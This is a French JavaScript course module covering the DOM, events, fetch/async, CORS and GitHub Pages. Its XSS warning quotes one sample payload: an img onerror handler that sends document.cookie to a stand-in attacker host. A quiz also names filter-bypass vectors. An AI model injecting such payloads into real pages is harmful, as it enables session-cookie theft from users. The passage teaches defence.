---
title: Web — JavaScript, DOM, événements, fetch et publication
subtitle: Rendre une page interactive, afficher les données d'une API et publier un site statique sur GitHub Pages.
domains: DATA, IA
tags: web, JavaScript, let, const, égalité stricte, fonctions fléchées, map filter reduce, déstructuration, DOM, querySelector, textContent, innerHTML, XSS, événements, délégation, async await, Promise, fetch, JSON, CORS, boucle d'événements, modules ES, GitHub Pages
niveau: Débutant à intermédiaire
duree: 85 min
objectifs: Écrire du JavaScript moderne en le comparant à Python ; manipuler le DOM sans faille XSS ; gérer les événements (dont la délégation) ; appeler une API avec fetch, async/await et une gestion d'erreurs correcte ; comprendre CORS et la boucle d'événements ; publier un site statique sur GitHub Pages.
---

::: goal Prérequis
- [[Cours/web/md/0-html-css|Module 1]] : HTML sémantique et CSS.
- **Python** (on comparera souvent) et notions d'**API REST** et de **JSON**.
:::

## 1. JavaScript pour qui connaît Python

```javascript
// Variables : const par défaut, let si la valeur change ; jamais var (portée de fonction, piégeuse)
const seuil = 0.5;
let compteur = 0;

// Types : number (un seul type numérique, flottant 64 bits), string, boolean, null, undefined, object, bigint
console.log(0.1 + 0.2);                 // 0.30000000000000004, comme en Python
console.log(typeof null);               // "object" : bizarrerie historique

// Égalité : TOUJOURS === (stricte), jamais == (avec conversions surprenantes)
console.log(0 == "", 0 === "");         // true false
console.log([] == false);               // true !

// Gabarits de chaînes (équivalent des f-strings)
const nom = "Ada";
console.log(`Bonjour ${nom}, ${2 + 3} messages`);

// Fonctions : déclaration classique ou fléchée
function aire(r) { return Math.PI * r ** 2; }
const carre = (x) => x * x;

// Tableaux et méthodes fonctionnelles (comme les compréhensions de Python)
const scores = [0.91, 0.42, 0.77, 0.13];
const positifs = scores.filter((s) => s >= seuil);                 // [s for s in scores if s >= seuil]
const pourcents = scores.map((s) => Math.round(s * 100) + " %");
const moyenne = scores.reduce((acc, s) => acc + s, 0) / scores.length;
console.log(positifs, pourcents, moyenne.toFixed(4));

// Objets (≈ dict) et déstructuration
const client = { id: 7, nom: "Ada", segment: "premium" };
const { id, segment } = client;                    // extraire des propriétés
const copie = { ...client, segment: "standard" };  // ≈ {**client, "segment": "standard"}
console.log(id, segment, copie.segment, client.segment);

// Valeurs absentes : ?. et ??
const reponse = { data: null };
console.log(reponse.data?.score ?? "pas de score");   // pas de score

// Le tri par défaut compare des CHAÎNES
console.log([10, 9, 1].sort());                    // [ 1, 10, 9 ]
console.log([10, 9, 1].sort((a, b) => a - b));     // [ 1, 9, 10 ]
```

| Python | JavaScript | Piège |
| --- | --- | --- |
| `None` | `null` et `undefined` | deux « absences » ; `?.` et `??` les gèrent |
| `==` | `===` | `==` convertit les types |
| `len(xs)` | `xs.length` | — |
| `for x in xs:` | `for (const x of xs)` | `for…in` parcourt les **clés** |
| `dict` | objet `{}` ou `Map` | les clés d'un objet sont des chaînes |
| `sorted(xs)` | `xs.toSorted((a, b) => a - b)` | `sort()` sans comparateur trie en texte et **modifie** le tableau |

## 2. Le DOM : manipuler la page

Le navigateur transforme le HTML en un arbre d'objets, le **DOM** (*Document Object Model*), que JavaScript peut lire et modifier.

```javascript
const titre = document.querySelector("h1");           // premier élément correspondant (sélecteur CSS)
const cartes = document.querySelectorAll(".carte");   // tous (NodeList, itérable avec for…of)

titre.textContent = "Churn clients — mars";            // remplace le texte
titre.classList.add("actif");                           // add / remove / toggle / contains
titre.dataset.version = "2";                            // attribut data-version="2"

const li = document.createElement("li");               // créer puis insérer
li.textContent = "Nouveau modèle déployé";
document.querySelector("#journal").append(li);
```

::: warn `innerHTML` et le XSS
`element.innerHTML = "<b>" + commentaire + "</b>"` **interprète** le texte comme du HTML. Si `commentaire` vaut `<img src=x onerror="fetch('https://pirate.example/?c='+document.cookie)">`, le code de l'attaquant s'exécute : c'est une faille **XSS**. Règle : pour insérer une donnée, utiliser **`textContent`** (ou `createElement`), qui affiche le texte tel quel. `innerHTML` n'est acceptable qu'avec du HTML que l'on contrôle entièrement (voir [[Cours/securite-applicative/md/0-owasp-injections-web|Sécurité applicative]]).
:::

## 3. Événements

```javascript
const bouton = document.querySelector("#filtres-btn");
const panneau = document.querySelector("#filtres");

bouton.addEventListener("click", () => {
  const ouvert = bouton.getAttribute("aria-expanded") === "true";
  bouton.setAttribute("aria-expanded", String(!ouvert));   // accessibilité : annoncer l'état
  panneau.hidden = ouvert;
});

// Formulaire : intercepter l'envoi pour le traiter en JavaScript
document.querySelector("form").addEventListener("submit", (event) => {
  event.preventDefault();                                   // empêche le rechargement de la page
  const donnees = Object.fromEntries(new FormData(event.target));
  console.log(donnees);                                     // { anciennete: "12" } : valeurs en chaînes !
});

// Délégation : UN écouteur sur le parent gère aussi les éléments ajoutés plus tard
document.querySelector("#liste-modeles").addEventListener("click", (event) => {
  const btn = event.target.closest("button[data-id]");      // remonte jusqu'au bouton cliqué
  if (btn) console.log("supprimer le modèle", btn.dataset.id);
});
```

Les événements **remontent** (*bubbling*) de l'élément cliqué vers ses ancêtres : c'est ce qui rend la délégation possible. Elle évite d'attacher mille écouteurs à mille lignes d'un tableau.

## 4. Asynchrone : Promise, async/await et fetch

JavaScript dans le navigateur s'exécute sur **un seul thread**. Une opération longue (requête réseau) ne bloque pas : elle renvoie une **Promise** (un résultat futur), et la **boucle d'événements** exécute la suite quand le résultat arrive.

```javascript
console.log("1. début");
setTimeout(() => console.log("4. timer (file des tâches)"), 0);
Promise.resolve().then(() => console.log("3. promesse (microtâche)"));
console.log("2. fin du code synchrone");
// Ordre : 1, 2, 3, 4. Le code synchrone d'abord, puis les microtâches (promesses), puis les tâches (timers)
```

`fetch` renvoie une promesse de réponse HTTP. Le piège majeur : elle n'est **rejetée qu'en cas d'erreur réseau**. Un 404 ou un 500 **réussit** du point de vue de `fetch` ; il faut tester `response.ok`.

```javascript
async function chargerPredictions(url, { timeoutMs = 5000 } = {}) {
  const response = await fetch(url, {
    headers: { Accept: "application/json" },
    signal: AbortSignal.timeout(timeoutMs),       // ne jamais attendre indéfiniment
  });
  if (!response.ok) {                             // 4xx / 5xx : fetch ne lève PAS d'erreur tout seul
    throw new Error(`HTTP ${response.status} sur ${url}`);
  }
  return response.json();                         // lecture et parsing du corps (asynchrones)
}

async function afficher() {
  const zone = document.querySelector("#resultats");
  zone.textContent = "Chargement…";
  try {
    const predictions = await chargerPredictions("/api/predictions?limit=20");
    zone.replaceChildren(...predictions.map((p) => {
      const li = document.createElement("li");
      li.textContent = `${p.client} : ${(p.score * 100).toFixed(1)} %`;   // textContent : pas de XSS
      return li;
    }));
  } catch (err) {
    zone.textContent = "Impossible de charger les prédictions.";
    console.error(err);
  }
}

// Envoyer du JSON (POST)
async function predire(features) {
  const r = await fetch("/api/predict", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(features),
  });
  if (!r.ok) throw new Error(`HTTP ${r.status}`);
  return r.json();
}

// Paralléliser des requêtes indépendantes
// const [kpis, modeles] = await Promise.all([fetch("/api/kpis").then(r => r.json()), fetch("/api/modeles").then(r => r.json())]);
```

::: def CORS (Cross-Origin Resource Sharing)
Par sécurité, le navigateur applique la **same-origin policy** : une page servie depuis `https://moi.github.io` ne peut pas lire la réponse d'une requête vers `https://api.monprojet.fr` (origine différente : schéma, domaine **ou** port), **sauf** si l'API l'autorise avec l'en-tête `Access-Control-Allow-Origin`. Pour certaines requêtes (`PUT`, JSON, en-têtes personnalisés), le navigateur envoie d'abord une requête de vérification `OPTIONS` (*preflight*). L'erreur CORS se corrige donc **côté serveur** (en FastAPI : `CORSMiddleware` avec une liste d'origines précises, pas `*` si on envoie des cookies), jamais côté client. Et CORS ne protège pas l'API : `curl` l'ignore totalement.
:::

## 5. Organiser le code : modules ES

```html
<script type="module" src="app.js"></script>   <!-- type="module" implique déjà defer -->
```

```javascript
// api.js
export async function getJSON(url) { /* … */ }

// app.js
import { getJSON } from "./api.js";
```

Les modules ont une portée propre (pas de variables globales accidentelles) et s'exécutent en mode strict. Ils ne fonctionnent pas en `file://` (double-clic) : il faut un serveur local, par exemple `python -m http.server 8000`. Pour un gros projet, on ajoute un outil de build (Vite) et éventuellement un framework (React, Vue, Svelte) ou TypeScript, mais les bases ci-dessus restent valables.

## 6. Publier un site statique sur GitHub Pages

Un site **statique** n'est qu'un ensemble de fichiers (HTML, CSS, JS, images) : pas de serveur applicatif à maintenir. GitHub Pages l'héberge gratuitement à partir d'un dépôt.

1. Mettre `index.html` à la racine du dépôt (ou dans `docs/`).
2. Dans **Settings → Pages**, choisir la source : **Deploy from a branch** (branche `main`, dossier `/` ou `/docs`) ou **GitHub Actions** (si le site doit être construit, par exemple avec Vite ou MkDocs).
3. Le site est publié sur `https://<utilisateur>.github.io/<depot>/`.

| Piège | Explication |
| --- | --- |
| liens absolus `/style.css` | le site est servi sous `/<depot>/` : préférer des chemins **relatifs** (`style.css`, `./assets/app.js`) |
| fichiers ou dossiers commençant par `_` ignorés | Jekyll (utilisé par défaut pour le déploiement depuis une branche) les ignore : ajouter un fichier vide `.nojekyll` |
| casse des noms de fichiers | Windows ignore la casse, le serveur non : `Logo.png` ≠ `logo.png` |
| cache | après un déploiement, forcer le rechargement ; avec un service worker, changer sa version (comme `sw.js` de ce portail) |
| secrets | tout est **public** : aucune clé d'API dans le JavaScript d'un site statique |

Ce portail en est un exemple : HTML, CSS et JS servis par GitHub Pages, un **service worker** pour le mode hors ligne, et des cours en Markdown lus par `fetch` puis rendus dans le navigateur.

::: quiz Quiz 2.1 — fetch et erreurs
Une API renvoie `404 Not Found`. Que se passe-t-il avec `const data = await (await fetch(url)).json();` dans un `try/catch` ?

- [ ] `fetch` lève une erreur, le `catch` affiche « 404 »
- [x] `fetch` réussit ; l'erreur éventuelle vient de `.json()` si le corps n'est pas du JSON, sinon on traite un corps d'erreur comme des données
- [ ] Le navigateur affiche une page 404 à la place du site
- [ ] La promesse ne se résout jamais
  > `fetch` ne rejette que sur une erreur **réseau** (DNS, coupure, CORS, timeout). Un statut HTTP d'erreur est une réponse valide : il faut tester `response.ok` (vrai pour 200-299) et lever soi-même l'erreur.
:::

::: quiz Quiz 2.2 — Prédire l'ordre
Qu'affiche ce code ?

```javascript
console.log("A");
setTimeout(() => console.log("B"), 0);
Promise.resolve().then(() => console.log("C"));
console.log("D");
```

- [ ] A B C D
- [ ] A C B D
- [x] A D C B
- [ ] A D B C
  > Le code synchrone s'exécute d'abord (A, D). Ensuite viennent les **microtâches** (callbacks de promesses : C), puis les **tâches** comme les timers (B), même avec un délai de 0.
:::

::: quiz Quiz 2.3 — Sécurité
Un tableau de bord affiche les commentaires des utilisateurs avec `div.innerHTML = commentaire`. Que faut-il faire ?

- [ ] Rien, le navigateur filtre les scripts
- [ ] Remplacer `<script>` par une chaîne vide avant l'insertion
- [x] Utiliser `div.textContent = commentaire`
- [ ] Passer la page en HTTPS
  > Un filtrage maison est toujours contournable (`<img onerror=…>`, `<svg onload=…>`). `textContent` n'interprète rien. Si l'on doit vraiment afficher du HTML riche fourni par un utilisateur, on le **nettoie** avec une bibliothèque éprouvée (DOMPurify) et on ajoute une politique CSP.
:::

::: exo Exercice 2 — Mini-client pour une API de prédiction
Une API FastAPI expose `POST /predict` qui reçoit `{"anciennete": 12, "panier_moyen": 54.5}` et renvoie `{"proba_churn": 0.73}`. Écris le JavaScript d'un formulaire qui :

1. envoie les valeurs du formulaire en JSON (convertir les chaînes en nombres) ;
2. affiche le résultat en pourcentage, sans risque XSS ;
3. désactive le bouton pendant la requête et affiche un message clair en cas d'erreur HTTP, réseau ou timeout.
?? Voir la solution
```javascript
const form = document.querySelector("#form-churn");
const sortie = document.querySelector("#resultat");
const bouton = form.querySelector("button[type=submit]");

form.addEventListener("submit", async (event) => {
  event.preventDefault();
  const brut = Object.fromEntries(new FormData(form));        // valeurs = chaînes
  const corps = {
    anciennete: Number(brut.anciennete),
    panier_moyen: Number(brut.panier_moyen),
  };
  if (Object.values(corps).some(Number.isNaN)) {
    sortie.textContent = "Valeurs numériques invalides.";
    return;
  }

  bouton.disabled = true;
  sortie.textContent = "Calcul en cours…";
  try {
    const r = await fetch("/predict", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(corps),
      signal: AbortSignal.timeout(5000),
    });
    if (!r.ok) throw new Error(`Le serveur a répondu ${r.status}`);
    const { proba_churn } = await r.json();
    sortie.textContent = `Probabilité de churn : ${(proba_churn * 100).toFixed(1)} %`;
  } catch (err) {
    sortie.textContent = err.name === "TimeoutError"
      ? "Le serveur met trop de temps à répondre."
      : `Erreur : ${err.message}`;
  } finally {
    bouton.disabled = false;                                   // toujours réactiver, succès ou échec
  }
});
```

Points clés : `preventDefault` pour garder la page ; conversion explicite avec `Number` (et contrôle de `NaN`) ; test de `r.ok` ; `textContent` partout ; `finally` pour réactiver le bouton. Pour l'accessibilité, ajouter `aria-live="polite"` sur `#resultat` afin que le lecteur d'écran annonce le résultat. Si la page et l'API ne sont pas sur la même origine, configurer `CORSMiddleware` côté FastAPI.
:::

::: culture Repères
- **1995** : Brendan Eich crée JavaScript en une dizaine de jours chez Netscape ; il est normalisé sous le nom **ECMAScript** (ECMA-262) en 1997.
- **2005** : Jesse James Garrett nomme **AJAX** (mises à jour sans recharger la page). **2009** : Node.js amène JavaScript côté serveur.
- **2015** : ES6/ES2015 (`let`, `const`, fonctions fléchées, promesses, modules) ; depuis, une version par an. `fetch` remplace `XMLHttpRequest`.

Ressources : [MDN : Guide JavaScript](https://developer.mozilla.org/fr/docs/Web/JavaScript/Guide), [MDN : Utiliser fetch](https://developer.mozilla.org/fr/docs/Web/API/Fetch_API/Using_Fetch), [MDN : CORS](https://developer.mozilla.org/fr/docs/Web/HTTP/CORS), [javascript.info](https://javascript.info/), [Documentation GitHub Pages](https://docs.github.com/fr/pages).
:::

## Synthèse

| Thème | À retenir |
| --- | --- |
| Syntaxe | `const`/`let`, `===`, gabarits `${}`, fonctions fléchées, `map`/`filter`/`reduce`, déstructuration, `?.` et `??`, `sort` avec comparateur |
| DOM | `querySelector`, `textContent` (jamais `innerHTML` avec une donnée), `createElement`, `classList` |
| Événements | `addEventListener`, `preventDefault`, bubbling et délégation avec `closest` |
| Asynchrone | un thread + boucle d'événements ; code synchrone, puis microtâches, puis tâches ; `async`/`await` avec `try`/`catch` |
| fetch | tester `response.ok`, timeout avec `AbortSignal.timeout`, `JSON.stringify` + `Content-Type` |
| CORS | protection du navigateur, réglée côté serveur ; ne protège pas l'API |
| Publication | GitHub Pages, chemins relatifs, `.nojekyll`, aucun secret côté client |

## 🔗 Voir aussi

- **Matière** : [[Cours/web/Index Web|Index Développement web]] · [[Cours/Index général|Index général]]
- **Précédent** : [[Cours/web/md/0-html-css|HTML sémantique, accessibilité et CSS responsive]]
- **Liens** : [[Cours/api/Index API|APIs REST & FastAPI]] · [[Cours/securite-applicative/md/0-owasp-injections-web|Sécurité applicative]] · [[Cours/cicd/Index CI-CD|CI/CD]]
